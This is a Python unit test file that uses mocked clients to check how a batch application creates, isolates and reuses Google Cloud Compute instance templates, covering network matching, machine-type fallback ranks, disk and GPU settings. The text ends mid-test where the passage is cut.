# Copyright 2026 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

"""Unit tests for instance template isolation in foldrun_app.core.batch."""

from unittest.mock import MagicMock, patch

import pytest
from google.api_core import exceptions as gexc

from foldrun_app.core.batch import (
    DEFAULT_BATCH_CONTAINER_IMAGE,
    build_instance_flexibility_policy,
    get_or_create_instance_template,
    submit_batch_job,
)


def _make_mock_template(
    name: str,
    network: str,
    subnet: str,
    self_link: str,
    *,
    machine_type: str = "n1-standard-8",
    disk_type: str = "pd-balanced",
    disk_size_gb: int = 50,
    source_image: str = DEFAULT_BATCH_CONTAINER_IMAGE,
    enable_secure_boot: bool = True,
    enable_vtpm: bool = True,
    enable_integrity_monitoring: bool = True,
    service_account_email: str = "batch-compute-sa@test-proj.iam.gserviceaccount.com",
    access_configs: list | None = None,
    ipv6_access_configs: list | None = None,
    can_ip_forward: bool = False,
    tags_items: list | None = None,
    scheduling: object | None = None,
    reservation_affinity: object | None = None,
    metadata_items: list | None = None,
    guest_accelerators: list | None = None,
    extra_nics: list | None = None,
    extra_disks: list | None = None,
) -> MagicMock:
    tmpl = MagicMock()
    tmpl.name = name
    tmpl.self_link = self_link
    tmpl.properties.machine_type = machine_type
    nic = MagicMock()
    nic.network = network
    nic.subnetwork = subnet
    nic.access_configs = list(access_configs) if access_configs is not None else []
    nic.ipv6_access_configs = list(ipv6_access_configs) if ipv6_access_configs is not None else []
    tmpl.properties.network_interfaces = [nic] + (list(extra_nics) if extra_nics else [])
    tmpl.properties.can_ip_forward = can_ip_forward
    tmpl.properties.tags.items = list(tags_items) if tags_items is not None else []
    tmpl.properties.scheduling = scheduling
    tmpl.properties.reservation_affinity = reservation_affinity
    boot_disk = MagicMock()
    boot_disk.boot = True
    boot_disk.auto_delete = True
    boot_disk.source = ""
    boot_disk.initialize_params.disk_type = disk_type
    boot_disk.initialize_params.disk_size_gb = disk_size_gb
    boot_disk.initialize_params.source_image = source_image
    tmpl.properties.disks = [boot_disk] + (list(extra_disks) if extra_disks else [])
    tmpl.properties.metadata.items = list(metadata_items) if metadata_items is not None else []
    tmpl.properties.guest_accelerators = (
        list(guest_accelerators) if guest_accelerators is not None else []
    )
    tmpl.properties.shielded_instance_config.enable_secure_boot = enable_secure_boot
    tmpl.properties.shielded_instance_config.enable_vtpm = enable_vtpm
    tmpl.properties.shielded_instance_config.enable_integrity_monitoring = (
        enable_integrity_monitoring
    )
    sa = MagicMock()
    sa.email = service_account_email
    sa.scopes = ["https://www.googleapis.com/auth/cloud-platform"]
    tmpl.properties.service_accounts = [sa]
    return tmpl


class TestInstanceTemplateIsolation:
    """Verify instance templates are isolated by region, network, and subnetwork."""

    @patch("google.cloud.compute_v1.InstanceTemplatesClient")
    def test_cross_region_and_cross_network_templates_do_not_collide(self, mock_client_cls):
        """Templates for different regions/VPCs/subnets must not collide or be reused."""
        store: dict[str, MagicMock] = {}
        client = MagicMock()
        mock_client_cls.return_value = client

        def fake_get(project: str, instance_template: str):
            if instance_template in store:
                return store[instance_template]
            raise gexc.NotFound(f"NotFound: {instance_template}")

        def fake_insert(project: str, instance_template_resource):
            name = instance_template_resource.name
            nic = instance_template_resource.properties.network_interfaces[0]
            store[name] = _make_mock_template(
                name=name,
                network=nic.network,
                subnet=nic.subnetwork,
                self_link=f"projects/{project}/global/instanceTemplates/{name}",
            )
            op = MagicMock()
            op.result.return_value = None
            return op

        client.get.side_effect = fake_get
        client.insert.side_effect = fake_insert

        link_us_central = get_or_create_instance_template(
            project_id="test-proj",
            machine_type="n1-standard-8",
            network="projects/test-proj/global/networks/vpc-a",
            subnet="projects/test-proj/regions/us-central1/subnetworks/subnet-a",
        )
        link_us_east = get_or_create_instance_template(
            project_id="test-proj",
            machine_type="n1-standard-8",
            network="projects/test-proj/global/networks/vpc-a",
            subnet="projects/test-proj/regions/us-east1/subnetworks/subnet-b",
        )
        link_other_vpc = get_or_create_instance_template(
            project_id="test-proj",
            machine_type="n1-standard-8",
            network="projects/test-proj/global/networks/vpc-b",
            subnet="projects/test-proj/regions/us-central1/subnetworks/subnet-a",
        )

        assert link_us_central != link_us_east
        assert link_us_central != link_other_vpc
        assert link_us_east != link_other_vpc
        assert len(store) == 3

    @patch("google.cloud.compute_v1.InstanceTemplatesClient")
    def test_same_region_and_network_reuses_template(self, mock_client_cls):
        """Identical (machine_type, network, subnet, ssd) reuses existing template."""
        client = MagicMock()
        mock_client_cls.return_value = client

        net = "projects/test-proj/global/networks/vpc-a"
        sub = "projects/test-proj/regions/us-central1/subnetworks/subnet-a"
        existing = _make_mock_template(
            name="existing-template",
            network=f"https://www.googleapis.com/compute/v1/{net}",
            subnet=f"https://www.googleapis.com/compute/v1/{sub}",
            self_link="projects/test-proj/global/instanceTemplates/existing-template",
        )
        client.get.return_value = existing

        link = get_or_create_instance_template(
            project_id="test-proj",
            machine_type="n1-standard-8",
            network=net,
            subnet=sub,
        )

        assert link == existing.self_link
        client.insert.assert_not_called()

    @patch("google.cloud.compute_v1.InstanceTemplatesClient")
    def test_mismatched_existing_template_nic_is_not_reused(self, mock_client_cls):
        """An existing template whose NIC does not match network/subnet is not reused."""
        client = MagicMock()
        mock_client_cls.return_value = client

        wrong_existing = _make_mock_template(
            name="wrong-template",
            network="projects/test-proj/global/networks/other-vpc",
            subnet="projects/test-proj/regions/us-west1/subnetworks/other-subnet",
            self_link="projects/test-proj/global/instanceTemplates/wrong-template",
        )
        created = _make_mock_template(
            name="created-template",
            network="projects/test-proj/global/networks/vpc-a",
            subnet="projects/test-proj/regions/us-central1/subnetworks/subnet-a",
            self_link="projects/test-proj/global/instanceTemplates/created-template",
        )
        from google.api_core import exceptions as gexc

        client.get.side_effect = [wrong_existing, gexc.NotFound("no replacement yet"), created]
        op = MagicMock()
        op.result.return_value = None
        client.insert.return_value = op

        link = get_or_create_instance_template(
            project_id="test-proj",
            machine_type="n1-standard-8",
            network="projects/test-proj/global/networks/vpc-a",
            subnet="projects/test-proj/regions/us-central1/subnetworks/subnet-a",
        )

        assert link == created.self_link
        client.insert.assert_called_once()
        first_queried_name = client.get.call_args_list[0].kwargs["instance_template"]
        inserted_name = client.insert.call_args.kwargs["instance_template_resource"].name
        assert inserted_name != first_queried_name
        assert inserted_name.startswith(first_queried_name + "-")

    @patch("google.cloud.compute_v1.ProjectsClient")
    @patch("google.cloud.compute_v1.InstanceTemplatesClient")
    def test_shared_vpc_project_id_vs_number_reuses_template(
        self, mock_client_cls, mock_projects_cls
    ):
        """Shared VPC template returned with host project ID matches host project number ONLY when resolved via Project.name."""
        from foldrun_app.core import batch as batch_mod

        batch_mod._PROJECT_NUMBER_CACHE.clear()
        proj_client = MagicMock()
        # Simulate real Compute Engine response where Project.id is Compute's internal
        # 64-bit resource ID (NOT the GCP project number) and Project.name is the project ID.
        proj_obj = MagicMock()
        proj_obj.name = "host-proj-id"
        proj_obj.id = 4722338990526448224
        proj_client.get.side_effect = lambda project: (
            proj_obj if project == "123456789012" else MagicMock(name="other-proj", id=999)
        )
        mock_projects_cls.return_value = proj_client

        client = MagicMock()
        mock_client_cls.return_value = client

        existing = _make_mock_template(
            name="shared-vpc-template",
            network="https://www.googleapis.com/compute/v1/projects/host-proj-id/global/networks/shared-vpc",
            subnet="https://www.googleapis.com/compute/v1/projects/host-proj-id/regions/us-central1/subnetworks/shared-sub",
            self_link="projects/service-proj/global/instanceTemplates/shared-vpc-template",
            service_account_email="batch-compute-sa@service-proj.iam.gserviceaccount.com",
        )
        client.get.return_value = existing

        link = get_or_create_instance_template(
            project_id="service-proj",
            machine_type="n1-standard-8",
            network="projects/123456789012/global/networks/shared-vpc",
            subnet="projects/123456789012/regions/us-central1/subnetworks/shared-sub",
        )

        assert link == existing.self_link
        client.insert.assert_not_called()
        proj_client.get.assert_called_once_with(project="123456789012")

        # Different host project with identical VPC/subnet names MUST NOT be reused
        wrong_host = _make_mock_template(
            name="foreign-vpc-template",
            network="https://www.googleapis.com/compute/v1/projects/other-host-proj/global/networks/shared-vpc",
            subnet="https://www.googleapis.com/compute/v1/projects/other-host-proj/regions/us-central1/subnetworks/shared-sub",
            self_link="projects/service-proj/global/instanceTemplates/foreign-vpc-template",
            service_account_email="batch-compute-sa@service-proj.iam.gserviceaccount.com",
        )
        assert (
            batch_mod._template_nic_matches(
                wrong_host,
                "projects/123456789012/global/networks/shared-vpc",
                "projects/123456789012/regions/us-central1/subnetworks/shared-sub",
            )
            is False
        )

    @patch("google.cloud.compute_v1.SubnetworksClient")
    @patch("google.cloud.compute_v1.ProjectsClient")
    def test_shared_vpc_subnetwork_fallback_when_projects_get_forbidden(
        self, mock_projects_cls, mock_subnets_cls
    ):
        """When compute.projects.get is forbidden on a Shared VPC host project, fall back to SubnetworksClient."""
        from foldrun_app.core import batch as batch_mod

        batch_mod._PROJECT_NUMBER_CACHE.clear()
        mock_projects_cls.return_value.get.side_effect = PermissionError("403 projects.get")
        sub_obj = MagicMock()
        sub_obj.self_link = (
            "https://www.googleapis.com/compute/v1/projects/host-proj-id"
            "/regions/us-central1/subnetworks/shared-sub"
        )
        mock_subnets_cls.return_value.get.return_value = sub_obj

        existing = _make_mock_template(
            name="shared-vpc-template",
            network="https://www.googleapis.com/compute/v1/projects/host-proj-id/global/networks/shared-vpc",
            subnet="https://www.googleapis.com/compute/v1/projects/host-proj-id/regions/us-central1/subnetworks/shared-sub",
            self_link="projects/service-proj/global/instanceTemplates/shared-vpc-template",
            service_account_email="batch-compute-sa@service-proj.iam.gserviceaccount.com",
        )
        assert (
            batch_mod._template_nic_matches(
                existing,
                "projects/123456789012/global/networks/shared-vpc",
                "projects/123456789012/regions/us-central1/subnetworks/shared-sub",
            )
            is True
        )
        mock_subnets_cls.return_value.get.assert_called_once_with(
            project="123456789012", region="us-central1", subnetwork="shared-sub"
        )

    @patch("google.cloud.resourcemanager_v3.ProjectsClient")
    @patch("google.cloud.compute_v1.SubnetworksClient")
    @patch("google.cloud.compute_v1.ProjectsClient")
    def test_shared_vpc_project_resolution_fails_closed_when_all_apis_fail(
        self, mock_projects_cls, mock_subnets_cls, mock_rm_cls
    ):
        """If all project resolution APIs fail, numeric vs ID comparison fails closed (False)."""
        from foldrun_app.core import batch as batch_mod

        batch_mod._PROJECT_NUMBER_CACHE.clear()
        mock_projects_cls.return_value.get.side_effect = PermissionError("403")
        mock_subnets_cls.return_value.get.side_effect = PermissionError("403")
        mock_rm_cls.return_value.get_project.side_effect = PermissionError("403")

        existing = _make_mock_template(
            name="shared-vpc-template",
            network="https://www.googleapis.com/compute/v1/projects/host-proj-id/global/networks/shared-vpc",
            subnet="https://www.googleapis.com/compute/v1/projects/host-proj-id/regions/us-central1/subnetworks/shared-sub",
            self_link="projects/service-proj/global/instanceTemplates/shared-vpc-template",
            service_account_email="batch-compute-sa@service-proj.iam.gserviceaccount.com",
        )
        assert (
            batch_mod._template_nic_matches(
                existing,
                "projects/123456789012/global/networks/shared-vpc",
                "projects/123456789012/regions/us-central1/subnetworks/shared-sub",
            )
            is False
        )


class TestInstanceFlexibilityAndTemplates:
    """Verify Cloud Batch Gen 3/4 InstanceFlexibilityPolicy and instance template setup."""

    def test_build_instance_flexibility_policy(self):
        """Gen 3/4 InstanceFlexibilityPolicy ranks C4/C4D/C3/C3D/N4/N4D shapes."""
        # 1. c4-standard-4-lssd -> rank 1: [c4-standard-4-lssd],
        #    rank 2: [c3-standard-4-lssd] (C4D and C3D -lssd start at 8 vCPUs)
        p_c4 = build_instance_flexibility_policy("c4-standard-4-lssd")
        assert list(p_c4.instance_selections["rank-1"].machine_types) == [
            "c4-standard-4-lssd",
        ]
        assert p_c4.instance_selections["rank-1"].rank == 1
        assert list(p_c4.instance_selections["rank-2"].machine_types) == [
            "c3-standard-4-lssd",
        ]
        assert p_c4.instance_selections["rank-2"].rank == 2
        assert "rank-3" not in p_c4.instance_selections

        # 2. c4-highmem-32-lssd -> rank 1: [c4-highmem-32-lssd, c4d-highmem-32-lssd],
        #    rank 2: [c3d-highmem-30-lssd]
        p_hm = build_instance_flexibility_policy("c4-highmem-32-lssd")
        assert list(p_hm.instance_selections["rank-1"].machine_types) == [
            "c4-highmem-32-lssd",
            "c4d-highmem-32-lssd",
        ]
        assert list(p_hm.instance_selections["rank-2"].machine_types) == ["c3d-highmem-30-lssd"]
        assert "rank-3" not in p_hm.instance_selections

        # 3. n4-standard-2 -> rank 1: [n4-standard-2, n4d-standard-2],
        #    rank 2: [c4-standard-2, c4d-standard-2],
        #    rank 3: [c3-standard-4, c3d-standard-4]
        p_n4_2 = build_instance_flexibility_policy("n4-standard-2")
        assert list(p_n4_2.instance_selections["rank-1"].machine_types) == [
            "n4-standard-2",
            "n4d-standard-2",
        ]
        assert list(p_n4_2.instance_selections["rank-2"].machine_types) == [
            "c4-standard-2",
            "c4d-standard-2",
        ]
        assert list(p_n4_2.instance_selections["rank-3"].machine_types) == [
            "c3-standard-4",
            "c3d-standard-4",
        ]

        # 4. n4-standard-4 -> rank 1: [n4-standard-4, n4d-standard-4],
        #    rank 2: [c4-standard-4, c4d-standard-4, c3-standard-4, c3d-standard-4]
        p_n4_4 = build_instance_flexibility_policy("n4-standard-4")
        assert list(p_n4_4.instance_selections["rank-1"].machine_types) == [
            "n4-standard-4",
            "n4d-standard-4",
        ]
        assert list(p_n4_4.instance_selections["rank-2"].machine_types) == [
            "c4-standard-4",
            "c4d-standard-4",
            "c3-standard-4",
            "c3d-standard-4",
        ]

        # 5. c4-standard-16 (Hyperdisk ML hydration ladder)
        p_hyd = build_instance_flexibility_policy("c4-standard-16")
        assert list(p_hyd.instance_selections["rank-1"].machine_types) == [
            "c4-standard-16",
            "c4d-standard-16",
        ]
        assert list(p_hyd.instance_selections["rank-2"].machine_types) == [
            "n4-standard-16",
            "n4d-standard-16",
        ]
        assert list(p_hyd.instance_selections["rank-3"].machine_types) == [
            "c3d-standard-16",
        ]

    @patch("google.cloud.compute_v1.InstanceTemplatesClient")
    def test_gen4_lssd_and_hyperdisk_instance_templates(self, mock_client_cls):
        """Gen 3/4 Hyperdisk shapes create a single boot-disk-only template; legacy Gen 1/2 attaches SCRATCH SSDs."""
        inserted = []
        client = MagicMock()
        mock_client_cls.return_value = client

        def fake_get(project: str, instance_template: str):
            for t in inserted:
                if t.name == instance_template:
                    m = _make_mock_template(
                        name=t.name,
                        network=t.properties.network_interfaces[0].network,
                        subnet=t.properties.network_interfaces[0].subnetwork,
                        self_link=f"projects/{project}/global/instanceTemplates/{t.name}",
                    )
                    m.properties.disks = t.properties.disks
                    return m
            raise gexc.NotFound("NotFound")

        def fake_insert(project: str, instance_template_resource):
            inserted.append(instance_template_resource)
            op = MagicMock()
            op.result.return_value = None
            return op

        client.get.side_effect = fake_get
        client.insert.side_effect = fake_insert

        get_or_create_instance_template(
            project_id="p",
            machine_type="c4-standard-4-lssd",
            network="projects/p/global/networks/default",
            subnet="projects/p/regions/us-central1/subnetworks/default",
            local_ssd_count=1,
        )
        c4_tmpl = inserted[-1]
        assert len(c4_tmpl.properties.disks) == 1
        assert c4_tmpl.properties.disks[0].initialize_params.disk_type == "hyperdisk-balanced"

        get_or_create_instance_template(
            project_id="p",
            machine_type="n4-standard-4",
            network="projects/p/global/networks/default",
            subnet="projects/p/regions/us-central1/subnetworks/default",
            local_ssd_count=1,
        )
        n4_tmpl = inserted[-1]
        assert len(n4_tmpl.properties.disks) == 1
        assert n4_tmpl.properties.disks[0].initialize_params.disk_type == "hyperdisk-balanced"

        get_or_create_instance_template(
            project_id="p",
            machine_type="n2d-standard-8",
            network="projects/p/global/networks/default",
            subnet="projects/p/regions/us-central1/subnetworks/default",
            local_ssd_count=1,
        )
        n2d_tmpl = inserted[-1]
        assert len(n2d_tmpl.properties.disks) == 2
        assert n2d_tmpl.properties.disks[0].initialize_params.disk_type == "pd-balanced"
        assert n2d_tmpl.properties.disks[1].type_ == "SCRATCH"
        assert n2d_tmpl.properties.disks[1].initialize_params.disk_type == "local-ssd"

    def test_databases_yaml_uses_right_sized_gen4_machine_types(self):
        """databases.yaml entries use right-sized Gen 4 shapes (n4-standard-2/4, c4-standard-4-lssd) without redundant local_ssd_count."""
        from foldrun_app.core.download import load_manifest

        dbs = load_manifest()["databases"]
        assert dbs["boltz2_cache"]["machine_type"] == "n4-standard-2"
        assert dbs["esmfold2_fast_cache"]["machine_type"] == "n4-standard-4"
        assert dbs["esmfold2_cache"]["machine_type"] == "n4-standard-4"
        for ssd_db in ("uniref90", "mgnify", "uniprot", "pdb_mmcif", "pdb70", "uniref30"):
            assert dbs[ssd_db]["machine_type"] == "c4-standard-4-lssd"
            assert "local_ssd_count" not in dbs[ssd_db]

    @patch("foldrun_app.core.batch.get_or_create_instance_template")
    @patch("foldrun_app.core.batch.batch_v1.BatchServiceClient")
    def test_submit_batch_job_wires_lssd_preamble_and_flexibility_policy(
        self, mock_batch_cls, mock_get_tmpl
    ):
        mock_get_tmpl.return_value = "projects/p/global/instanceTemplates/t"
        mock_client = MagicMock()
        mock_created = MagicMock()
        mock_created.name = "projects/p/locations/us-central1/jobs/j1"
        mock_client.create_job.return_value = mock_created
        mock_batch_cls.return_value = mock_client

        submit_batch_job(
            project_id="p",
            region="us-central1",
            zone="us-central1-a",
            job_id="j1",
            script="echo ok",
            machine_type="c4-standard-4-lssd",
            vpc_network="projects/123/global/networks/default",
            subnet_name="default",
        )

        req = mock_client.create_job.call_args.kwargs["request"]
        script_text = req.job.task_groups[0].task_spec.runnables[0].script.text
        assert "_SSD_DEV=/dev/disk/by-id/google-local-nvme-ssd-0" in script_text
        assert 'if [ -b "$_SSD_DEV" ]; then\n    mkdir -p /mnt/scratch' in script_text
        flex = req.job.allocation_policy.instance_flexibility_policy
        assert list(flex.instance_selections["rank-1"].machine_types) == [
            "c4-standard-4-lssd",
        ]
        assert list(flex.instance_selections["rank-2"].machine_types) == [
            "c3-standard-4-lssd",
        ]
        assert "rank-3" not in flex.instance_selections
        # Phase 2 hard cut: zero NFS volumes attached to script jobs
        assert list(req.job.task_groups[0].task_spec.volumes) == []

    def test_build_instance_flexibility_policy_n4_8_and_n4_16_msa_ladders(self):
        """n4-standard-8 and n4-standard-16 define 3-rank Gen 3/4 CPU MSA fallback ladders."""
        p8 = build_instance_flexibility_policy("n4-standard-8")
        assert list(p8.instance_selections["rank-1"].machine_types) == [
            "n4-standard-8",
            "n4d-standard-8",
        ]
        assert list(p8.instance_selections["rank-2"].machine_types) == [
            "c4-standard-8",
            "c4d-standard-8",
        ]
        assert list(p8.instance_selections["rank-3"].machine_types) == [
            "c3-standard-8",
            "c3d-standard-8",
        ]

        p16 = build_instance_flexibility_policy("n4-standard-16")
        assert list(p16.instance_selections["rank-1"].machine_types) == [
            "n4-standard-16",
            "n4d-standard-16",
        ]
        assert list(p16.instance_selections["rank-2"].machine_types) == [
            "c4-standard-16",
            "c4d-standard-16",
        ]
        assert list(p16.instance_selections["rank-3"].machine_types) == [
            "c3d-standard-16",
        ]

    @patch("google.cloud.compute_v1.InstanceTemplatesClient")
    def test_container_cpu_and_gpu_flex_start_instance_templates(self, mock_client_cls):
        """Verify CPU 150GB hyperdisk vs GPU g2-standard-12 200GB pd-balanced FLEX_START vs legacy 50GB."""
        inserted = []
        client = MagicMock()
        mock_client_cls.return_value = client

        def fake_get(project: str, instance_template: str):
            for t in inserted:
                if t.name == instance_template:
                    m = _make_mock_template(
                        name=t.name,
                        network=t.properties.network_interfaces[0].network,
                        subnet=t.properties.network_interfaces[0].subnetwork,
                        self_link=f"projects/{project}/global/instanceTemplates/{t.name}",
                    )
                    m.properties.disks = t.properties.disks
                    m.properties.shielded_instance_config = t.properties.shielded_instance_config
                    m.properties.scheduling = t.properties.scheduling
                    return m
            raise gexc.NotFound("NotFound")

        def fake_insert(project: str, instance_template_resource):
            inserted.append(instance_template_resource)
            op = MagicMock()
            op.result.return_value = None
            return op

        client.get.side_effect = fake_get
        client.insert.side_effect = fake_insert

        net = "projects/p/global/networks/vpc-1"
        sub = "projects/p/regions/us-central1/subnetworks/sub-1"

        # 1. Legacy 50 GB debian-12 template preserved
        legacy_link = get_or_create_instance_template(
            project_id="p",
            machine_type="n4-standard-8",
            network=net,
            subnet=sub,
        )
        legacy_tmpl = inserted[-1]
        assert legacy_tmpl.properties.disks[0].initialize_params.disk_size_gb == 50
        assert (
            legacy_tmpl.properties.disks[0].initialize_params.source_image
            == "projects/debian-cloud/global/images/family/debian-12"
        )
        assert legacy_tmpl.properties.disks[0].initialize_params.disk_type == "hyperdisk-balanced"
        assert legacy_tmpl.properties.shielded_instance_config.enable_secure_boot is True

        # 2. Container CPU MSA template: 150 GB hyperdisk-balanced + debian-12 (org-policy-compliant) + secure boot ON
        assert (
            DEFAULT_BATCH_CONTAINER_IMAGE == "projects/debian-cloud/global/images/family/debian-12"
        )
        cpu_link = get_or_create_instance_template(
            project_id="p",
            machine_type="n4-standard-8",
            network=net,
            subnet=sub,
            boot_disk_size_gb=150,
            source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
        )
        cpu_tmpl = inserted[-1]
        assert cpu_link != legacy_link
        assert cpu_tmpl.properties.disks[0].initialize_params.disk_size_gb == 150
        assert (
            cpu_tmpl.properties.disks[0].initialize_params.source_image
            == DEFAULT_BATCH_CONTAINER_IMAGE
        )
        assert cpu_tmpl.properties.disks[0].initialize_params.disk_type == "hyperdisk-balanced"
        assert cpu_tmpl.properties.shielded_instance_config.enable_secure_boot is True
        assert cpu_tmpl.properties.shielded_instance_config.enable_vtpm is True
        assert cpu_tmpl.properties.shielded_instance_config.enable_integrity_monitoring is True

        # 3. GPU g2-standard-12 FLEX_START template: 200 GB pd-balanced, secure_boot=False, NO duplicate guest_accelerators
        gpu_flex_link = get_or_create_instance_template(
            project_id="p",
            machine_type="g2-standard-12",
            network=net,
            subnet=sub,
            boot_disk_size_gb=200,
            source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
            accelerator_type="NVIDIA_L4",
            accelerator_count=1,
            enable_flex_start=True,
            max_run_duration_seconds=14400,
        )
        gpu_tmpl = inserted[-1]
        assert "-gpu-flex-" in gpu_tmpl.name
        assert len(gpu_tmpl.name) <= 63
        assert gpu_tmpl.properties.disks[0].initialize_params.disk_type == "pd-balanced"
        assert gpu_tmpl.properties.disks[0].initialize_params.disk_size_gb == 200
        assert (
            gpu_tmpl.properties.disks[0].initialize_params.source_image
            == DEFAULT_BATCH_CONTAINER_IMAGE
        )
        assert gpu_tmpl.properties.shielded_instance_config.enable_secure_boot is False
        assert gpu_tmpl.properties.shielded_instance_config.enable_vtpm is True
        assert gpu_tmpl.properties.shielded_instance_config.enable_integrity_monitoring is True
        assert len(gpu_tmpl.properties.guest_accelerators) == 0
        assert gpu_tmpl.properties.scheduling.on_host_maintenance == "TERMINATE"
        assert gpu_tmpl.properties.scheduling.provisioning_model == "FLEX_START"
        assert gpu_tmpl.properties.scheduling.instance_termination_action == "DELETE"
        assert gpu_tmpl.properties.scheduling.max_run_duration.seconds == 14400
        assert gpu_tmpl.properties.reservation_affinity.consume_reservation_type == "NO_RESERVATION"

        # 4. GPU g2-standard-12 STANDARD template is isolated from FLEX_START template
        gpu_std_link = get_or_create_instance_template(
            project_id="p",
            machine_type="g2-standard-12",
            network=net,
            subnet=sub,
            boot_disk_size_gb=200,
            source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
            accelerator_type="NVIDIA_L4",
            accelerator_count=1,
            enable_flex_start=False,
        )
        gpu_std_tmpl = inserted[-1]
        assert gpu_std_link != gpu_flex_link
        assert "-gpu-" in gpu_std_tmpl.name
        assert "-gpu-flex-" not in gpu_std_tmpl.name
        assert gpu_std_tmpl.properties.scheduling.on_host_maintenance == "TERMINATE"
        assert gpu_std_tmpl.properties.scheduling.provisioning_model != "FLEX_START"

        # 5. Non-bundled GPU family (e.g. n1-standard-8) attaches guest_accelerators
        get_or_create_instance_template(
            project_id="p",
            machine_type="n1-standard-8",
            network=net,
            subnet=sub,
            boot_disk_size_gb=200,
            source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
            accelerator_type="nvidia-tesla-t4",
            accelerator_count=1,
        )
        n1_gpu_tmpl = inserted[-1]
        assert len(n1_gpu_tmpl.properties.guest_accelerators) == 1
        assert n1_gpu_tmpl.properties.guest_accelerators[0].accelerator_type == "nvidia-tesla-t4"
        assert n1_gpu_tmpl.properties.guest_accelerators[0].accelerator_count == 1

    @patch("google.cloud.compute_v1.InstanceTemplatesClient")
    def test_mismatched_gpu_secure_boot_or_boot_disk_triggers_replacement(self, mock_client_cls):
        """An existing template with wrong secure boot or boot disk size is not reused."""
        client = MagicMock()
        mock_client_cls.return_value = client

        net = "projects/p/global/networks/vpc-1"
        sub = "projects/p/regions/us-central1/subnetworks/sub-1"
        stale = _make_mock_template(
            name="stale-gpu-template",
            network=net,
            subnet=sub,
            self_link="projects/p/global/instanceTemplates/stale-gpu-template",
        )
        stale_disk = MagicMock()
        stale_disk.initialize_params.disk_type = "pd-balanced"
        stale_disk.initialize_params.disk_size_gb = 200
        stale_disk.initialize_params.source_image = DEFAULT_BATCH_CONTAINER_IMAGE
        stale.properties.disks = [stale_disk]
        stale.properties.shielded_instance_config.enable_secure_boot = True  # Wrong for GPU!

        replacement = _make_mock_template(
            name="replacement-gpu-template",
            network=net,
            subnet=sub,
            self_link="projects/p/global/instanceTemplates/replacement-gpu-template",
        )
        from google.api_core import exceptions as gexc

        client.get.side_effect = [stale, gexc.NotFound("no replacement yet"), replacement]
        op = MagicMock()
        op.result.return_value = None
        client.insert.return_value = op

        link = get_or_create_instance_template(
            project_id="p",
            machine_type="g2-standard-12",
            network=net,
            subnet=sub,
            boot_disk_size_gb=200,
            source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
            accelerator_type="NVIDIA_L4",
            accelerator_count=1,
            enable_flex_start=True,
        )
        assert link == replacement.self_link
        client.insert.assert_called_once()

    @patch("foldrun_app.core.batch.get_or_create_instance_template")
    @patch("foldrun_app.core.batch.batch_v1.BatchServiceClient")
    def test_submit_batch_job_wires_scratch_disk_preamble_and_attached_disk(
        self, mock_batch_cls, mock_get_tmpl
    ):
        """submit_batch_job mounts ephemeral /mnt/db-stage when scratch_disk_size_gb > 0 and forwards attached disks."""
        mock_get_tmpl.return_value = "projects/p/global/instanceTemplates/t"
        mock_client = MagicMock()
        mock_created = MagicMock()
        mock_created.name = "projects/p/locations/us-central1/jobs/j-stage"
        mock_client.create_job.return_value = mock_created
        mock_batch_cls.return_value = mock_client

        submit_batch_job(
            project_id="p",
            region="us-central1",
            zone="us-central1-a",
            job_id="j-stage",
            script="echo downloading",
            machine_type="n4-standard-2",
            vpc_network="projects/123/global/networks/default",
            subnet_name="default",
            scratch_disk_size_gb=250,
            attached_disk_source="psp-ref-db-20261214-180000",
            attached_disk_device_name="ref-db-hydrate",
            attached_disk_mode="READ_WRITE",
        )

        tmpl_kwargs = mock_get_tmpl.call_args.kwargs
        assert tmpl_kwargs["scratch_disk_size_gb"] == 250
        assert tmpl_kwargs["attached_disk_source"] == "psp-ref-db-20261214-180000"
        assert tmpl_kwargs["attached_disk_device_name"] == "ref-db-hydrate"
        assert tmpl_kwargs["attached_disk_mode"] == "READ_WRITE"

        req = mock_client.create_job.call_args.kwargs["request"]
        script_text = req.job.task_groups[0].task_spec.runnables[0].script.text
        assert "/dev/disk/by-id/google-db-stage" in script_text
        assert "/mnt/db-stage" in script_text
        assert "mkfs.ext4" in script_text
        assert list(req.job.task_groups[0].task_spec.volumes) == []

    @patch("google.cloud.compute_v1.InstanceTemplatesClient")
    def test_hyperdisk_and_scratch_disk_template_attachments_isolation_and_matching(
        self, mock_client_cls
    ):
        """Attached Hyperdisk ML & scratch disks isolate template names and enforce fail-closed matching."""
        from google.cloud import compute_v1

        from foldrun_app.core.batch import _template_boot_disk_matches

        inserted = []
        client = MagicMock()
        mock_client_cls.return_value = client

        def fake_get(project: str, instance_template: str):
            for t in inserted:
                if t.name == instance_template:
                    m = _make_mock_template(
                        name=t.name,
                        network=t.properties.network_interfaces[0].network,
                        subnet=t.properties.network_interfaces[0].subnetwork,
                        self_link=f"projects/{project}/global/instanceTemplates/{t.name}",
                        machine_type=t.properties.machine_type,
                    )
                    m.properties.disks = t.properties.disks
                    return m
            raise gexc.NotFound("NotFound")

        def fake_insert(project: str, instance_template_resource):
            inserted.append(instance_template_resource)
            op = MagicMock()
            op.result.return_value = None
            return op

        client.get.side_effect = fake_get
        client.insert.side_effect = fake_insert

        net = "projects/p/global/networks/vpc-1"
        sub = "projects/p/regions/us-central1/subnetworks/sub-1"

        # 1. Attached READ_ONLY Hyperdisk ML on n4-standard-8
        ro_link = get_or_create_instance_template(
            project_id="p",
            machine_type="n4-standard-8",
            network=net,
            subnet=sub,
            boot_disk_size_gb=150,
            source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
            attached_disk_source="psp-ref-db-20261214-180000",
            attached_disk_device_name="ref-db",
            attached_disk_mode="READ_ONLY",
        )
        ro_tmpl = inserted[-1]
        assert len(ro_tmpl.properties.disks) == 2
        attached = ro_tmpl.properties.disks[1]
        assert attached.boot is False
        assert attached.auto_delete is False
        assert attached.type_ == "PERSISTENT"
        assert attached.mode == "READ_ONLY"
        assert attached.source == "psp-ref-db-20261214-180000"
        assert attached.device_name == "ref-db"

        # Proto-plus AttachedDisk has empty AttachedDiskInitializeParams() (bool == False); must match!
        assert (
